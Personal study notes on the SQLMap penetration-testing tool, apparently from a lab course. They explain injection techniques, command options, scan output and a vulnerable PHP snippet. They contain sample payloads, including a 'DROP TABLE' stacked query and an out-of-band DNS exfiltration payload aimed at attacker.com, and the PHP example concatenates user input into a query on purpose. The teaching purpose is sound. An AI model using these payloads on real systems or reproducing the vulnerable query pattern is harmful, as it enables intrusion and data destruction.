<!-- repo-nav-marker -->
<p align="center"><a href="../"><b>← SQLMap Essentials</b></a> · <a href="../../"><b>Module Index</b></a></p>

<p align="center">
  <img src="https://img.shields.io/badge/SQLMap-Study%20Notes-00D4FF?style=for-the-badge" alt="SQLMap Study Notes">
  <img src="https://img.shields.io/badge/Use-Authorized%20Labs-9FEF00?style=for-the-badge" alt="Authorized Labs">
</p>

# SQLMap – Complete Study Notes

> Personal cybersecurity learning notes covering SQLMap, SQL Injection techniques, basic commands, scan options, and output analysis.

---

## Table of Contents

1. [Introduction to SQLMap](#1-introduction-to-sqlmap)
2. [SQLMap Features](#2-sqlmap-features)
3. [SQLMap Installation](#3-sqlmap-installation)
4. [Supported Databases](#4-supported-databases)
5. [Supported SQL Injection Techniques](#5-supported-sql-injection-techniques)
6. [Understanding SQL Injection Types](#6-understanding-sql-injection-types)
7. [Getting Started with SQLMap](#7-getting-started-with-sqlmap)
8. [SQLMap Help and Basic Options](#8-sqlmap-help-and-basic-options)
9. [Target Options](#9-target-options)
10. [Request Options](#10-request-options)
11. [Understanding a Vulnerable PHP Application](#11-understanding-a-vulnerable-php-application)
12. [Basic SQLMap Scan](#12-basic-sqlmap-scan)
13. [Understanding SQLMap Output](#13-understanding-sqlmap-output)
14. [SQLMap Output Messages Explained](#14-sqlmap-output-messages-explained)
15. [SQLMap Injection Points](#15-sqlmap-injection-points)
16. [SQLMap Output Directory](#16-sqlmap-output-directory)
17. [Important Commands Summary](#17-important-commands-summary)
18. [Security Notes](#18-security-notes)

---

# 1. Introduction to SQLMap

[SQLMap](https://github.com/sqlmapproject/sqlmap) is a free and open-source penetration testing tool written in Python.

It automates the process of detecting and exploiting SQL Injection (SQLi) vulnerabilities in web applications.

SQLMap has been continuously developed since 2006 and is still maintained.

Example:

```bash
python sqlmap.py -u 'http://inlanefreight.htb/page.php?id=5'
```

SQLMap can help penetration testers identify SQL Injection vulnerabilities and assess the security of database-driven web applications.

# 2. SQLMap Features

SQLMap provides several features for database security testing.

| Feature | Description |
|---|---|
| Target connection | Connects to the target URL |
| Injection detection | Detects SQL Injection vulnerabilities |
| Fingerprinting | Identifies the back-end DBMS |
| Enumeration | Collects database information |
| Optimization | Optimizes testing operations |
| Protection detection | Detects some security protections |
| Tamper scripts | Provides payload transformation options |
| Database retrieval | Retrieves database content |
| File system access | Supports certain database-related file operations |
| OS command execution | Supports certain advanced database configurations |

# 3. SQLMap Installation

SQLMap is pre-installed on many penetration-testing distributions, including Kali Linux.

### Install using APT

```bash
sudo apt update
sudo apt install sqlmap
```

### Check SQLMap version

```bash
sqlmap --version
```

### Install manually using Git

```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```

Navigate to the directory:

```bash
cd sqlmap-dev
```

Run SQLMap:

```bash
python sqlmap.py
```

# 4. Supported Databases

SQLMap supports many Database Management Systems (DBMS).

Some supported databases include:

| Database | Database |
|---|---|
| MySQL | Oracle |
| PostgreSQL | Microsoft SQL Server |
| SQLite | IBM DB2 |
| Microsoft Access | Firebird |
| Sybase | SAP MaxDB |
| Informix | MariaDB |
| HSQLDB | CockroachDB |
| TiDB | MemSQL |
| H2 | MonetDB |
| Apache Derby | Amazon Redshift |
| Vertica | Presto |
| Altibase | MimerSQL |
| CrateDB | Greenplum |
| Drizzle | Apache Ignite |
| Cubrid | InterSystems Cache |
| IRIS | eXtremeDB |
| FrontBase | Mckoi |

The SQLMap team periodically adds support for additional DBMS platforms.

# 5. Supported SQL Injection Techniques

SQLMap supports several SQL Injection techniques.

Run the following command to see advanced options:

```bash
sqlmap -hh
```

You can find the following option:

```text
--technique=TECH
```

The default technique string is:

```text
BEUSTQ
```

Each character represents a different SQL Injection technique.

| Character | SQL Injection Technique |
|---|---|
| B | Boolean-based blind |
| E | Error-based |
| U | UNION query-based |
| S | Stacked queries |
| T | Time-based blind |
| Q | Inline queries |

SQLMap also supports Out-of-band SQL Injection through DNS exfiltration.

# 6. Understanding SQL Injection Types

## 6.1 Boolean-Based Blind SQL Injection

Example:

```sql
AND 1=1
```

Boolean-based blind SQL Injection works by comparing TRUE and FALSE query results.

The application does not necessarily display database errors or extracted database information directly.

Instead, SQLMap compares server responses to identify whether a condition is TRUE or FALSE.

- TRUE: The response is generally similar to the normal response.
- FALSE: The response generally has a noticeable difference.

SQLMap uses response content, HTTP status codes, page titles, and other information to distinguish responses.

One request can provide approximately one bit of information.

Extracting actual data can require multiple requests per character.

Boolean-based blind SQL Injection is considered one of the common SQLi types in web applications.

## 6.2 Error-Based SQL Injection

Example:

```sql
AND GTID_SUBSET(@@version,0)
```

Error-based SQL Injection uses database error messages to retrieve information.

If database errors are included in the web application response, specially designed payloads may cause database errors that reveal requested information.

SQLMap supports error-based techniques for databases such as:

- MySQL
- PostgreSQL
- Oracle
- Microsoft SQL Server
- Sybase
- Vertica
- IBM DB2
- Firebird
- MonetDB

Error-based SQLi can be faster than most other techniques because it can retrieve chunks of information through individual requests.

## 6.3 UNION Query-Based SQL Injection

Example:

```sql
UNION ALL SELECT 1,@@version,3
```

UNION query-based SQL Injection uses the SQL UNION operator to combine the results of the original query with results from an injected query.

If the application displays query results in its response, additional database information may also appear.

This technique is considered the fastest SQL Injection type in an ideal scenario because it can retrieve information directly through the application response.

The number of columns in the original query is important when using UNION-based SQL Injection.

## 6.4 Stacked Queries

Example:

```sql
; DROP TABLE users
```

Stacked Queries are also known as piggy-backing.

This technique involves adding additional SQL statements after the original vulnerable SQL statement.

For example, additional SQL statements may include:

- INSERT
- UPDATE
- DELETE

The database platform must support the execution of multiple statements.

Microsoft SQL Server and PostgreSQL support stacked queries.

SQLMap can use this technique for certain advanced operations, depending on the database configuration and permissions.

## 6.5 Time-Based Blind SQL Injection

Example:

```sql
AND 1=IF(2>1,SLEEP(5),0)
```

Time-based blind SQL Injection uses response delays to identify TRUE and FALSE conditions.

- TRUE: The server response is noticeably delayed.
- FALSE: The response time remains similar to the normal response time.

SQLMap compares response times to identify intentional delays.

This technique is generally slower than Boolean-based blind SQL Injection.

It can be useful when the application does not display database errors or meaningful response differences.

## 6.6 Inline Queries

Example:

```sql
SELECT (SELECT @@version) from
```

Inline SQL Injection embeds one query inside another query.

This technique is uncommon because it requires the vulnerable web application to be written in a particular way.

SQLMap supports this type of SQL Injection.

## 6.7 Out-of-Band SQL Injection

Example:

```sql
LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\README.txt'))
```

Out-of-band SQL Injection is an advanced SQL Injection technique.

It can be useful when other techniques are unsupported or too slow.

SQLMap supports Out-of-band SQL Injection through DNS exfiltration.

In this technique, database information can be transferred through DNS requests.

For example:

```text
foo.attacker.com
```

The `foo` portion may represent information obtained from the database.

The SQLMap operator can collect the DNS requests to retrieve the information.

# 7. Getting Started with SQLMap

Before using SQLMap, it is important to understand its command-line options.

SQLMap provides different commands for configuring scans.

# 8. SQLMap Help and Basic Options

### Basic Help

```bash
sqlmap -h
```

Displays basic help information.

### Advanced Help

```bash
sqlmap -hh
```

Displays advanced help information, including additional options and techniques.

### Version

```bash
sqlmap --version
```

Displays the installed SQLMap version.

### Verbosity

```bash
sqlmap -v 3
```

Controls the amount of information displayed during a scan.

Verbosity levels:

| Level | Description |
|---|---|
| 0 | Show only Python error and critical messages |
| 1 | Show information and warning messages |
| 2 | Show debug messages |
| 3 | Show payloads |
| 4 | Show HTTP requests |
| 5 | Show HTTP response headers |
| 6 | Show HTTP response page content |

# 9. Target Options

Target options specify which target SQLMap should test.

| Option | Description |
|---|---|
| `-u URL` | Target URL |
| `-d DIRECT` | Direct connection to the database |
| `-l LOGFILE` | Parse target URLs from a proxy log file |
| `-m BULKFILE` | Scan multiple targets from a file |
| `-r REQUESTFILE` | Load an HTTP request from a file |
| `-g GOOGLEDORK` | Process Google dork search results |
| `-c CONFIGFILE` | Load options from a configuration file |

Example:

```bash
sqlmap -u "http://example.com/page.php?id=1"
```

# 10. Request Options

Request options allow SQLMap to customize HTTP requests.

| Option | Description |
|---|---|
| `-A` | HTTP User-Agent header |
| `-H` | Additional HTTP header |
| `--method` | Force an HTTP method |
| `--data` | Data string sent through POST |
| `--param-del` | Character used to split parameter values |
| `--cookie` | HTTP Cookie header value |
| `--cookie-del` | Character used to split cookie values |

Examples:

### Set User-Agent

```bash
sqlmap -u "http://example.com/page.php?id=1" -A "Mozilla/5.0"
```

### Add an HTTP Header

```bash
sqlmap -u "http://example.com/page.php?id=1" -H "X-Test: value"
```

### Specify HTTP Method

```bash
sqlmap -u "http://example.com/login.php" --method=POST
```

### Send POST Data

```bash
sqlmap -u "http://example.com/login.php" --data="username=test&password=test"
```

### Specify Cookies

```bash
sqlmap -u "http://example.com/page.php?id=1" --cookie="PHPSESSID=example"
```

# 11. Understanding a Vulnerable PHP Application

Consider the following PHP code:

```php
$link = mysqli_connect($host, $username, $password, $database, 3306);

$sql = "SELECT * FROM users WHERE id = " . $_GET["id"] . " LIMIT 0, 1";

$result = mysqli_query($link, $sql);

if (!$result)
    die("<b>SQL error:</b> ". mysqli_error($link) . "<br>\n");
```

### Understanding the Code

**1. Database Connection**

```php
$link = mysqli_connect($host, $username, $password, $database, 3306);
```

Connects the PHP application to a MySQL database.

**2. SQL Query**

```php
$sql = "SELECT * FROM users WHERE id = " . $_GET["id"] . " LIMIT 0, 1";
```

The application receives the `id` value from the URL.

It directly adds that value to the SQL query.

**3. Execute Query**

```php
$result = mysqli_query($link, $sql);
```

Executes the SQL query against the database.

**4. Error Handling**

```php
if (!$result)
    die("<b>SQL error:</b> ". mysqli_error($link) . "<br>\n");
```

If the query fails, the application displays a database error.

### Why Is This Code Vulnerable?

The application directly concatenates user-controlled input into an SQL query.

It does not properly separate user input from SQL commands.

This can create an SQL Injection vulnerability.

### Example URL

```text
http://www.example.com/vuln.php?id=1
```

Here:

- `vuln.php` is the PHP page.
- `id` is the GET parameter.
- `1` is the parameter value.

# 12. Basic SQLMap Scan

Example command:

```bash
sqlmap -u "http://www.example.com/vuln.php?id=1" --batch
```

### Command Explanation

| Part | Description |
|---|---|
| `sqlmap` | Starts SQLMap |
| `-u` | Specifies the target URL |
| URL | The target web application |
| `--batch` | Automatically uses default answers for interactive prompts |

### What Does `--batch` Do?

SQLMap may ask questions during a scan.

For example:

```text
Do you want to continue? [Y/n]
```

When using `--batch`, SQLMap automatically selects default answers instead of waiting for manual input.

### Example Scan Results

SQLMap may display information such as:

```text
[INFO] testing connection to the target URL

[INFO] testing if the target URL content is stable

[INFO] target URL content is stable

[INFO] GET parameter 'id' is dynamic

[INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable

[INFO] testing for SQL injection on GET parameter 'id'
```

It may later identify injection techniques such as:

- Boolean-based blind
- Error-based
- Time-based blind
- UNION query-based

Example environment information:

```text
Back-end DBMS: MySQL >= 5.0

Web server: Apache 2.2.9

Web application technology: PHP 5.2.6
```

These are example results from the exercise, not the requirements of every SQLMap scan.

# 13. Understanding SQLMap Output

SQLMap displays different messages during its scan.

Understanding these messages helps penetration testers identify:

- Whether a parameter may be vulnerable.
- Which SQL Injection technique is detected.
- Which DBMS is being used.
- How SQLMap confirms vulnerabilities.
- Where scan results are stored.

# 14. SQLMap Output Messages Explained

## 14.1 URL Content Is Stable

Message:

```text
target URL content is stable
```

Meaning:

The website returns consistent responses when SQLMap sends identical requests repeatedly.

Why is it important?

Stable responses make it easier to identify differences caused by SQL Injection tests.

## 14.2 Parameter Appears to Be Dynamic

Message:

```text
GET parameter 'id' appears to be dynamic
```

Meaning:

Changing the `id` parameter can change the website response.

Example:

```text
http://example.com/vuln.php?id=1
http://example.com/vuln.php?id=2
```

If the response changes, the parameter may be processed by the application.

A static parameter may indicate that its value is not being processed in the current context.

## 14.3 Parameter Might Be Injectable

Message:

```text
heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
```

Meaning:

SQLMap has detected an indication that the parameter might be vulnerable to SQL Injection.

A database error caused by an intentionally invalid input may indicate a possible SQL Injection vulnerability.

Important:

This is not final proof. SQLMap must perform additional tests to confirm the finding.

## 14.4 Parameter Might Be Vulnerable to XSS

Message:

```text
heuristic (XSS) test shows that GET parameter 'id' might be vulnerable to cross-site scripting (XSS) attacks
```

Meaning:

SQLMap performs a quick heuristic check for possible Cross-Site Scripting (XSS) vulnerabilities.

XSS is a vulnerability that can allow malicious scripts to execute in a user's browser.

SQLMap's primary purpose is SQL Injection testing, not complete XSS testing.

## 14.5 Back-End DBMS Is MySQL

Message:

```text
it looks like the back-end DBMS is 'MySQL'.
Do you want to skip test payloads specific for other DBMSes? Y/n
```

Meaning:

SQLMap suspects that the target uses MySQL.

It asks whether it should skip tests designed for other database systems.

This can reduce unnecessary testing.

## 14.6 Level and Risk Values

Message:

```text
for the remaining tests, do you want to include all tests for 'MySQL' extending provided level (1) and risk (1) values? Y/n
```

Meaning:

SQLMap asks whether it should perform additional MySQL-specific tests beyond the normal tests selected by the current level and risk settings.

- Level controls how extensively SQLMap tests.
- Risk controls the risk level of the payloads used.

Default values are normally level 1 and risk 1.

## 14.7 Reflective Values Found

Message:

```text
reflective value(s) found and filtering out
```

Meaning:

Parts of the SQLMap test payloads are appearing in the website response.

These reflected values can create unwanted noise when SQLMap compares responses.

SQLMap filters these values to improve response comparisons.

## 14.8 Parameter Appears to Be Boolean-Based Blind Injectable

Message:

```text
GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable (with --string="luther")
```

Meaning:

SQLMap has detected a possible Boolean-based Blind SQL Injection vulnerability in the `id` parameter.

Important part:

```text
--string="luther"
```

SQLMap recognized the constant string `luther` in the response.

It uses the appearance of this string to distinguish TRUE and FALSE responses.

Example conditions:

```sql
1=1
```

TRUE condition.

```sql
1=2
```

FALSE condition.

SQLMap can compare the responses to identify the difference.

This finding still needs additional validation to reduce false positives.

## 14.9 Time-Based Comparison Statistical Model

Message:

```text
time-based comparison requires a larger statistical model, please wait........... (done)
```

Meaning:

SQLMap collects normal response times to build a statistical model.

This helps it distinguish normal responses from intentionally delayed responses.

It is particularly useful in environments with high network latency.

## 14.10 Extending UNION Query Injection Technique Tests

Message:

```text
automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
```

Meaning:

SQLMap has found another possible SQL Injection technique.

Therefore, it increases the number of UNION-based tests.

UNION-based SQL Injection can require many requests to identify a usable payload.

SQLMap initially limits these tests to reduce unnecessary requests.

When another technique is detected, SQLMap may extend the testing range.

## 14.11 ORDER BY Technique Appears to Be Usable

Message:

```text
ORDER BY' technique appears to be usable.
This should reduce the time needed to find the right number of query columns.
```

Meaning:

SQLMap has found that the ORDER BY technique can help identify the number of columns in the vulnerable query.

Example:

```sql
ORDER BY 1
ORDER BY 2
ORDER BY 3
ORDER BY 4
```

If `ORDER BY 4` produces an error while `ORDER BY 3` works, this can indicate that the query has three columns.

SQLMap can use a binary-search approach to find the correct number of columns more efficiently.

The result depends on the affected query.

## 14.12 Parameter Is Vulnerable

Message:

```text
GET parameter 'id' is vulnerable.
Do you want to keep testing the others (if any)? y/N
```

Meaning:

SQLMap has confirmed that the `id` parameter is vulnerable to SQL Injection.

It asks whether you want to continue testing other parameters.

- `y` – Continue testing other parameters.
- `N` – Stop testing other parameters.

## 14.13 SQLMap Identified Injection Points

Message:

```text
sqlmap identified the following injection point(s) with a total of 46 HTTP(s) requests:
```

Meaning:

SQLMap displays the injection points it successfully identified.

The results can include:

- Parameter name.
- Injection type.
- Injection title.
- Payload used to confirm the vulnerability.

The example shows that SQLMap used 46 HTTP requests during detection.

This section provides evidence of successful SQL Injection detection.

## 14.14 Data Logged to Text Files

Message:

```text
fetched data logged to text files under '/home/user/.sqlmap/output/www.example.com'
```

Meaning:

SQLMap saves scan results, session information, logs, and retrieved data in this directory.

The directory structure is:

```text
/home/user/.sqlmap/output/
```

Each target has its own directory.

Example:

```text
/home/user/.sqlmap/output/www.example.com/
```

SQLMap can reuse stored session information during later scans to reduce unnecessary requests.

# 15. SQLMap Injection Points

An injection point is a parameter or input location where SQLMap has identified a usable SQL Injection vulnerability.

Example:

```text
Parameter: id

Type: GET

Title: AND boolean-based blind

Payload: ...
```

Important information:

| Field | Description |
|---|---|
| Parameter | The vulnerable input parameter |
| Type | The request parameter type |
| Title | The detected SQL Injection technique |
| Payload | The payload used for detection |

SQLMap lists findings that it has been able to verify as exploitable.

# 16. SQLMap Output Directory

SQLMap stores information about each target under:

```text
~/.sqlmap/output/
```

Example:

```text
/home/user/.sqlmap/output/www.example.com/
```

This directory can contain:

- Scan logs.
- Session information.
- Retrieved data.
- Target-specific output files.

SQLMap can use session information from previous scans to reduce the number of requests needed in future scans.

# 17. Important Commands Summary

| Command | Purpose |
|---|---|
| `sqlmap --version` | Check SQLMap version |
| `sqlmap -h` | Display basic help |
| `sqlmap -hh` | Display advanced help |
| `sqlmap -v 3` | Set verbosity level |
| `sqlmap -u "URL"` | Specify target URL |
| `sqlmap -r request.txt` | Load an HTTP request |
| `sqlmap -m targets.txt` | Load multiple targets |
| `sqlmap -c config.conf` | Load configuration |
| `sqlmap -u "URL" --batch` | Use default answers automatically |

# 18. Security Notes

- Only test websites and systems you own or have explicit permission to assess.
- Use authorized training environments such as Hack The Box and TryHackMe.
- Do not run SQLMap against public websites without permission.
- Keep testing within the scope agreed with the system owner.
- Document findings and report vulnerabilities responsibly.

---

## Learning Summary

In this section, I studied:

- What SQLMap is and how it works.
- SQLMap installation and basic commands.
- Supported database management systems.
- Boolean-based blind SQL Injection.
- Error-based SQL Injection.
- UNION query-based SQL Injection.
- Stacked queries.
- Time-based blind SQL Injection.
- Inline SQL Injection.
- Out-of-band SQL Injection.
- SQLMap help and target options.
- HTTP request options.
- How SQLMap detects vulnerable parameters.
- How to understand SQLMap scan output.
- How SQLMap identifies injection points.
- Where SQLMap stores scan results.

**Learning Goal:** Understand SQLMap fundamentals and learn how to interpret SQL Injection scan results during authorized penetration testing.
